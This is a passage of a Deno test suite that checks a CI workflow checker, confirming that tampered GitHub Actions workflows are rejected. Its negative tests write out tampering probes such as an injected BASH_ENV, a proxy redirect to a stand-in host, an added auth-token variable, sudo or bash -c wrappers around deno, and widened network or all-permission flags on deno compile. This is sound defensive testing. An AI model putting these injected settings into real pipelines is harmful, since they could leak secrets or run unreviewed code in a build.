  const node = "jobs:\n  n:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: npm test\n      - run: test -f deno.lock || true\n";
  assert.deepEqual(checkSources(goodJson, ciWith(), { ".github/workflows/n.yml": node }), []);
  // Any job that names deno is checked, in any file, and so is a composite action.
  const other = "jobs:\n  o:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: npx deno test -A packages/cli/\n";
  assert.match(checkSources(goodJson, ciWith(), { ".github/workflows/o.yml": other }).join("\n"), /o\.yml: job o, step 1: uses actions\/checkout@v4 is not on the allowlist/);
  const action = "runs:\n  using: composite\n  steps:\n    - run: deno test -A packages/cli/\n      shell: bash\n";
  assert.match(
    checkSources(goodJson, ciWith(), { ".github/actions/cli/action.yml": action }).join("\n"),
    /action\.yml: runs, step 1: run is not on the allowlist/,
  );
  // A job that calls a reusable workflow, or uses a local action, is checked.
  const reusable = "jobs:\n  r:\n    uses: ./.github/workflows/other.yml\n";
  assert.match(checkSources(goodJson, ciWith(), { ".github/workflows/r.yml": reusable }).join("\n"), /job r: key uses is not allowed/);
  const local = "jobs:\n  l:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: ./.github/actions/x\n      - run: npm test\n";
  assert.match(checkSources(goodJson, ciWith(), { ".github/workflows/l.yml": local }).join("\n"), /job l, step 1: uses \.\/\.github\/actions\/x is not on the allowlist/);
});

// Review r4 S3: the flow form of a local-action step fails the file, as the block form fails the job.
Deno.test("checkSources: a flow-list step with a local action fails the file", () => {
  const wf = "name: x\non:\n  pull_request:\njobs:\n  l:\n    runs-on: ubuntu-latest\n    steps: [uses: ./.github/actions/run-cli]\n";
  assert.match(checkSources(goodJson, ciWith(), { ".github/workflows/l.yml": wf }).join("\n"), /l\.yml: line 7: /);
});

// Review r4 S1: the three CLI runs count only in a job ci-ok needs, so a red step fails the gate.
Deno.test("checkSources: the CLI runs must sit in a job ci-ok needs", () => {
  const moved = ciWith().replace("  deno:\n", "  cli:\n");
  assert.match(checkSources(goodJson, moved).join("\n"), /ci\.yml: no job runs the allowlisted step CLI net \(127\.0\.0\.1\) in a job ci-ok needs/);
  // The real split from the review: the steps moved out of job deno into a new job cli.
  const real = read("../../../../.github/workflows/ci.yml").replaceAll("\r\n", "\n");
  const start = real.indexOf("      # U4.2: the CLI under Deno");
  const end = real.indexOf("\n  db:\n");
  assert.ok(start > 0 && end > start);
  const header = [
    "  cli:",
    "    name: CLI privacy",
    "    needs: changes",
    "    if: needs.changes.outputs.code == 'true'",
    "    runs-on: ubuntu-latest",
    "    timeout-minutes: 10",
    "    defaults:",
    "      run:",
    "        shell: bash",
    "    steps:",
    `      - uses: ${CHECKOUT}`,
    "        with:",
    "          persist-credentials: false",
    `      - uses: ${SETUP_DENO}`,
    "        with:",
    "          deno-version: 2.8.1",
  ].join("\n");
  const split = `${real.slice(0, start)}\n${header}\n${real.slice(start, end)}\n${real.slice(end)}`;
  assert.match(checkSources(goodJson, split).join("\n"), /no job runs the allowlisted step .* in a job ci-ok needs/);
});

// Review r4 S2: workflow-level env (BASH_ENV, DENO_DIR, HTTPS_PROXY) and defaults reach every step.
Deno.test("checkSources: workflow-level env and defaults fail in a file with a checked job", () => {
  for (const top of [
    "env:\n  BASH_ENV: packages/cli/test/privacy/ci-env.sh\n",
    "env:\n  DENO_DIR: .deno-cache\n  HTTPS_PROXY: http://proxy.example:3128\n",
    "defaults:\n  run:\n    working-directory: packages/cli/test\n",
  ]) {
    const key = top.split(":")[0];
    const ci = ciWith().replace("name: CI\n", `name: CI\n${top}`);
    assert.match(checkSources(goodJson, ci).join("\n"), new RegExp(`ci\\.yml: workflow-level ${key} is not allowed`), top);
    const other = `${top}jobs:\n  o:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: ${CHECKOUT}\n        with:\n          persist-credentials: false\n      - run: DENO_NO_PACKAGE_JSON=1 deno check --frozen supabase/functions/*/index.ts\n        shell: bash\n`;
    assert.match(checkSources(goodJson, ciWith(), { ".github/workflows/o.yml": other }).join("\n"), new RegExp(`o\\.yml: workflow-level ${key} is not allowed`), top);
  }
  // A workflow with no checked job may keep its own env.
  const plain = "env:\n  FOO: bar\njobs:\n  n:\n    runs-on: ubuntu-latest\n    steps:\n      - run: npm test\n";
  assert.deepEqual(checkSources(goodJson, ciWith(), { ".github/workflows/n.yml": plain }), []);
});

Deno.test("checkSources: a ci.yml with no ci-ok job is refused", () => {
  const without = ciWith().replace(CI_OK_YML, "");
  assert.notEqual(without, ciWith());
  assert.match(checkSources(goodJson, without).join("\n"), /ci\.yml: job ci-ok is missing/);
  assert.match(checkSources(goodJson, "name: CI\non:\n  pull_request:\n").join("\n"), /ci\.yml: job ci-ok is missing/);
});

// ci.yml's ci-ok gate names deno but is pinned whole (CI_OK_JOB); any change to it is checked.
Deno.test("checkSources: the ci-ok gate passes only as pinned", () => {
  const real = read("../../../../.github/workflows/ci.yml");
  const added = real.replace('          exit "$fail"', '          deno test -A packages/cli/\n          exit "$fail"');
  assert.notEqual(added, real);
  assert.match(checkSources(goodJson, added).join("\n"), /ci\.yml: job ci-ok, step 1: run is not on the allowlist/);
  // biome-ignore lint/suspicious/noTemplateCurlyInString: workflow text, not a template
  const envAdded = real.replace("          R_DENO: ${{ needs.deno.result }}", "          R_DENO: ${{ needs.deno.result }}\n          DENO_DIR: /x");
  assert.notEqual(envAdded, real);
  assert.match(checkSources(goodJson, envAdded).join("\n"), /ci\.yml: job ci-ok, step 1: env DENO_DIR is not allowed/);
  // Only ci.yml's ci-ok is pinned: the same job in another file is held to the allowlist.
  const ciOk = real.slice(real.indexOf("  ci-ok:"));
  assert.match(checkSources(goodJson, ciWith(), { ".github/workflows/g.yml": `jobs:\n${ciOk}` }).join("\n"), /g\.yml: job ci-ok/);
});

// U4.9a: release.yml's build job compiles the CLI, so it names deno. It runs deno compile, which no
// allowlisted run may, so it is pinned whole (RELEASE_BUILD_JOB): any change fails until the pin
// is updated in a reviewed PR.
Deno.test("checkSources: release.yml's build job passes only as pinned", () => {
  const real = read("../../../../.github/workflows/release.yml").replaceAll("\r\n", "\n");
  const path = ".github/workflows/release.yml";
  assert.deepEqual(checkSources(goodJson, ciWith(), { [path]: real }), []);
  const pinned = /release\.yml: job build: not the pinned release build job/;
  for (const [from, to] of [
    // compile gains network, or a step runs the CLI's tests with every permission
    ["--no-remote --no-npm \\\n", "--no-remote --no-npm --allow-net \\\n"],
    ["          deno --version\n", "          deno --version\n          deno test -A packages/cli/\n"],
    ["          deno --version\n", "          deno --version\n          deno test --cached-only --allow-net packages/cli/\n"],
    // the step that checks deno downloaded no runtime is dropped
    ["            exit 1\n          fi\n          ls -l dist\n", "          ls -l dist\n"],
  ]) {
    const changed = real.replace(from, to);
    assert.notEqual(changed, real, from);
    assert.match(checkSources(goodJson, ciWith(), { [path]: changed }).join("\n"), pinned, to);
  }
  // Workflow-level env reaches the pinned job's steps (BASH_ENV can redefine deno).
  const env = real.replace("\njobs:\n", "\nenv:\n  BASH_ENV: x\n\njobs:\n");
  assert.match(checkSources(goodJson, ciWith(), { [path]: env }).join("\n"), /release\.yml: workflow-level env is not allowed/);
  // Only release.yml's build job is pinned: the same job in another file is held to the allowlist.
  const other = checkSources(goodJson, ciWith(), { ".github/workflows/r2.yml": real }).join("\n");
  assert.match(other, /r2\.yml: job build, step \d+: run is not on the allowlist/);
});

// PR #108 review r1 S1: the pin is a full, readable copy of the parsed job (as CI_OK_JOB is), so a
// pin update shows the reviewer the whole job.
Deno.test("release.yml's build job: the pin is a full copy of the parsed job", () => {
  const doc = parseYamlSubset(read("../../../../.github/workflows/release.yml")) as { jobs: { build: unknown } };
  // The reader builds null-prototype objects; compare the data, as checkSources does.
  assert.deepEqual(RELEASE_BUILD_JOB, JSON.parse(JSON.stringify(doc.jobs.build)));
});

// Behind the pin, releaseBuildProblems holds the job's shape: deno runs only as `deno --version`,
// `deno check` or `deno compile` of packages/cli/src/main.ts with --no-remote --no-npm and no
// permission but --allow-env; no new action, env key or command that hands deno a path.
Deno.test("releaseBuildProblems: the pinned job passes and each bad shape fails", () => {
  const real = read("../../../../.github/workflows/release.yml").replaceAll("\r\n", "\n");
  const build = (yml: string) => (parseYamlSubset(yml) as { jobs: { build: Parameters<typeof releaseBuildProblems>[0] } }).jobs.build;
  assert.deepEqual(releaseBuildProblems(RELEASE_BUILD_JOB), []);
  assert.deepEqual(releaseBuildProblems(build(real)), []);
  const check = "--frozen --no-remote --no-npm packages/cli/src/main.ts\n";
  const compile = "--frozen --no-remote --no-npm \\\n";
  const version = "          deno --version\n";
  const add = (line: string) => `${version}          ${line}\n`;
  const probes: [string, string, RegExp][] = [
    // a permission flag but --allow-env
    [compile, "--frozen --no-remote --no-npm --allow-net \\\n", /--allow-net/],
    [check, "--frozen --no-remote --no-npm --allow-read packages/cli/src/main.ts\n", /--allow-read/],
    [check, "--frozen --no-remote --no-npm -A packages/cli/src/main.ts\n", /-A/],
    [compile, "--frozen --no-remote --no-npm --allow-import \\\n", /--allow-import/],
    // --no-remote --no-npm dropped from check or compile
    [check, "--frozen packages/cli/src/main.ts\n", /deno check needs --no-remote/],
    [compile, "--frozen --no-remote \\\n", /deno compile needs --no-npm/],
    // deno run, a bare path or a second path argument
    [version, add("deno run packages/cli/src/main.ts"), /deno run/],
    [version, add("deno ./tools/x.ts"), /deno \.\/tools\/x\.ts/],
    [version, add("./bin/deno tools/x.ts"), /deno tools\/x\.ts/],
    [check, "--frozen --no-remote --no-npm packages/cli/src/main.ts ./tools/x.ts\n", /\.\/tools\/x\.ts/],
    [version, "          deno --version tools/x.ts\n", /deno --version takes no argument/],
    // deno inside another command, or a variable that can hide a flag
    [version, add('bash -c "deno run x.ts"'), /deno run/],
    [version, add("sudo deno test -A packages/cli/"), /sudo .*deno/],
    [version, add("deno check --no-remote --no-npm $FLAGS packages/cli/src/main.ts"), /\$FLAGS/],
    [version, add("DENO_DIR=/x deno --version"), /DENO_DIR=/],
    // a new action, or an env key the job did not have (DENO_*, BASH_ENV)
    ["      - name: Check (frozen", "      - uses: ./.github/actions/x\n      - name: Check (frozen", /uses \.\/\.github\/actions\/x/],
    ["      DENO_NO_UPDATE_CHECK: \"1\"\n", "      DENO_NO_UPDATE_CHECK: \"1\"\n      DENO_DIR: /x\n", /job env DENO_DIR/],
    ["      DENO_NO_UPDATE_CHECK: \"1\"\n", "      DENO_NO_UPDATE_CHECK: \"1\"\n      BASH_ENV: /x\n", /job env BASH_ENV/],
    ["          DENO_DL: ", "          DENO_AUTH_TOKENS: x@example.com\n          DENO_DL: ", /env DENO_AUTH_TOKENS/],
  ];
  for (const [from, to, want] of probes) {
    const changed = real.replace(from, to);
    assert.notEqual(changed, real, to);
    assert.match(releaseBuildProblems(build(changed)).join("\n"), want, to);
  }
});

// U4.9b: the baked permissions. Every deno compile in the build job passes exactly RELEASE_PERMS: no
// prompt, the six env vars main.ts reads, net to the published-data host on 443 only, read and write.
Deno.test("release.yml: every deno compile bakes exactly RELEASE_PERMS", () => {
  const real = read("../../../../.github/workflows/release.yml").replaceAll("\r\n", "\n");
  const build = (yml: string) => (parseYamlSubset(yml) as { jobs: { build: Parameters<typeof releaseBuildProblems>[0] } }).jobs.build;
  const host = new URL(DEFAULT_BASE_URL).hostname;
  assert.equal(host, "edgewatchlist.com");
  assert.deepEqual(RELEASE_PERMS, [
    "--no-prompt",
    "--allow-env=HOME,USERPROFILE,LOCALAPPDATA,XDG_DATA_HOME,XDG_STATE_HOME,XDG_CONFIG_HOME",
    `--allow-net=${host}:443`,
    "--allow-read",
    "--allow-write",
  ]);
  // The env list is the one main.ts reads, so the binary cannot read any other variable.
  const main = read("../../src/main.ts");
  const vars = main.match(/for \(const k of \[([^\]]*)\]\)/)?.[1].replace(/[\s"]/g, "");
  assert.equal(`--allow-env=${vars}`, RELEASE_PERMS[1]);
  const compiles = denoCommands(read("../../../../.github/workflows/release.yml")).filter((l) => /\bdeno compile\b/.test(l));
  assert.ok(compiles.length >= 1, "a deno compile line");
  for (const line of compiles) for (const p of RELEASE_PERMS) assert.ok(line.split(/\s+/).includes(p), `${p} in ${line}`);
  assert.deepEqual(releaseBuildProblems(build(real)), []);
  const compile = "--no-prompt \\\n";
  const probes: [string, RegExp][] = [
    ["--no-prompt --allow-net \\\n", /--allow-net is not an allowed flag on deno compile/],
    ["--no-prompt --allow-net=example.com:443 \\\n", /--allow-net=example\.com:443 is not an allowed flag/],
    ["--no-prompt --allow-net=ujrvslhtxmigiztsiwdo.supabase.co:443 \\\n", /--allow-net=ujrvslhtxmigiztsiwdo\.supabase\.co:443 is not an allowed flag/],
    ["--no-prompt --allow-run \\\n", /--allow-run is not an allowed flag/],
    ["--no-prompt --allow-ffi \\\n", /--allow-ffi is not an allowed flag/],
    ["--no-prompt --allow-sys \\\n", /--allow-sys is not an allowed flag/],
    ["--no-prompt -A \\\n", /-A is not an allowed flag/],
    ["--no-prompt --allow-all \\\n", /--allow-all is not an allowed flag/],
    ["--no-prompt --allow-env \\\n", /--allow-env is not an allowed flag/],
    ["\\\n", /deno compile needs --no-prompt/],
  ];
  for (const [to, want] of probes) {
    const changed = real.replace(compile, to);
    assert.notEqual(changed, real, to);
    assert.match(releaseBuildProblems(build(changed)).join("\n"), want, to);
  }
  // Each baked permission dropped from compile fails.
  for (const p of RELEASE_PERMS.slice(1)) {
    const changed = real.replace(` ${p}`, "");
    assert.notEqual(changed, real, p);
    assert.match(releaseBuildProblems(build(changed)).join("\n"), new RegExp(`deno compile needs ${p.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}`), p);
  }
  // deno check bakes nothing, so it takes no permission flag at all.
  const check = "--frozen --no-remote --no-npm packages/cli/src/main.ts\n";
  const withEnv = real.replace(check, `--frozen --no-remote --no-npm ${RELEASE_PERMS[1]} packages/cli/src/main.ts\n`);
  assert.notEqual(withEnv, real);
  assert.match(releaseBuildProblems(build(withEnv)).join("\n"), /--allow-env=.* is not an allowed flag on deno check/);
});

// U4.9b: the build job compiles each target twice and records whether the hashes match.
Deno.test("release.yml: the build job compiles twice and records the comparison", () => {
  const doc = parseYamlSubset(read("../../../../.github/workflows/release.yml")) as { jobs: { build: { steps: { name?: string; run?: string }[] } } };
  const step = doc.jobs.build.steps.find((s) => s.name === "Compile four targets, twice");
  assert.ok(step?.run, "the compile step");
  assert.match(step.run, /for dir in dist "\$RUNNER_TEMP\/rebuild"; do/);
  assert.match(step.run, /cmp -s/);
  // Compared and recorded only (the unit spec): the summary must not claim a reproducible build.
  assert.match(step.run, /## Build comparison .*hashes compared and recorded, a difference does not fail the build/);
  assert.doesNotMatch(step.run, /Reproducible/i);
  assert.match(step.run, /GITHUB_STEP_SUMMARY/);
});

// R1 privacy-3: deno compile bakes OTEL_DENO into the binary, which would then send console output
// over OTLP without --allow-net, so the compile step sets it empty whatever the runner holds.
// R2 supplychain-1: OTEL_DENO_TRACING/_METRICS/_CONSOLE are baked too, so the step also sets
// OTEL_SDK_DISABLED, which turns all of them off.
Deno.test("release.yml: the compile step sets OTEL_DENO empty and OTEL_SDK_DISABLED", () => {
  const doc = parseYamlSubset(read("../../../../.github/workflows/release.yml")) as { jobs: { build: { steps: { name?: string; env?: Record<string, string> }[] } } };
  const step = doc.jobs.build.steps.find((s) => s.name === "Compile four targets, twice");
  assert.equal(step?.env?.OTEL_DENO, "");
  assert.equal(step?.env?.OTEL_SDK_DISABLED, "true");
});

// U4.9b: the smoke job runs each binary on its own OS runner, is pinned whole, and gates publish.
Deno.test("release.yml: the smoke job is pinned, covers the four targets on their own OS, and publish needs it", () => {
  const real = read("../../../../.github/workflows/release.yml").replaceAll("\r\n", "\n");
  const doc = parseYamlSubset(real) as { jobs: Record<string, Record<string, unknown>> };
  assert.deepEqual(RELEASE_SMOKE_JOB, JSON.parse(JSON.stringify(doc.jobs.smoke)));
  assert.deepEqual(releaseSmokeProblems(RELEASE_SMOKE_JOB), []);
  const include = (doc.jobs.smoke.strategy as { matrix: { include: { os: string; target: string }[] } }).matrix.include;
  assert.deepEqual(include.map((m) => m.target).sort(), ["aarch64-apple-darwin", "x86_64-apple-darwin", "x86_64-pc-windows-msvc", "x86_64-unknown-linux-gnu"]);
  assert.deepEqual(include.map((m) => m.os.split("-")[0]).sort(), ["macos", "macos", "ubuntu", "windows"]);
  // Not on the tag-only path: the smoke job has no `if`, so a pull request dry run runs it too.
  assert.equal(doc.jobs.smoke.if, undefined);
  assert.deepEqual(doc.jobs.publish.needs, ["build", "smoke"]);
  // It runs --version, then check on the sample CSV against the golden files (release-smoke.test.ts).
  const smokeRun = String((doc.jobs.smoke.steps as { run?: string }[])[2].run);
  assert.match(smokeRun, /version=\$\(cli --version\)/);
  assert.match(smokeRun, /diff -u packages\/cli\/test\/fixtures\/release-smoke\/example\.stdout -/);
  assert.match(smokeRun, /diff -u packages\/cli\/test\/fixtures\/release-smoke\/example\.stderr /);
  assert.match(smokeRun, /cli check --inventory packages\/cli\/test\/fixtures\/release-smoke\/example\.csv /);
  assert.match(smokeRun, /\| diff -u packages\/cli\/test\/fixtures\/release-smoke\/example\.files -/);
  // R1 supplychain-1: on a tag push the tag must be v<CLI_VERSION>, checked before publish (which needs smoke).
  const tagCheck = 'if [ "$GITHUB_REF_TYPE" = tag ] && [ "$GITHUB_REF_NAME" != "v$want" ]; then';
  assert.ok(smokeRun.includes(`${tagCheck}\n  echo "tag $GITHUB_REF_NAME does not match`), "tag check");
  assert.ok(smokeRun.indexOf("want=$(sed") < smokeRun.indexOf(tagCheck), "the tag check reads CLI_VERSION first");
  const path = ".github/workflows/release.yml";
  assert.deepEqual(checkSources(goodJson, ciWith(), { [path]: real }), []);
  const pinned = /release\.yml: job smoke: not the pinned release smoke job/;
  const probes: [string, string, RegExp][] = [
    ['          chmod +x "dist', '          deno run -A x.ts\n          chmod +x "dist', /job smoke: step 3: names deno/],
    ['          chmod +x "dist', '          bash -c "deno run x.ts"\n          chmod +x "dist', /job smoke: step 3: names deno/],
    ["        shell: bash\n", "", /job smoke: step 3: run needs shell: bash/],
    ["    timeout-minutes: 10\n", "    timeout-minutes: 10\n    container: node:22\n", /job smoke: key container is not allowed/],
  ];
  for (const [from, to, want] of probes) {
    const changed = real.replace(from, to);
    assert.notEqual(changed, real, to);
    const got = checkSources(goodJson, ciWith(), { [path]: changed }).join("\n");
    assert.match(got, pinned, to);
    assert.match(got, want, to);
  }
});
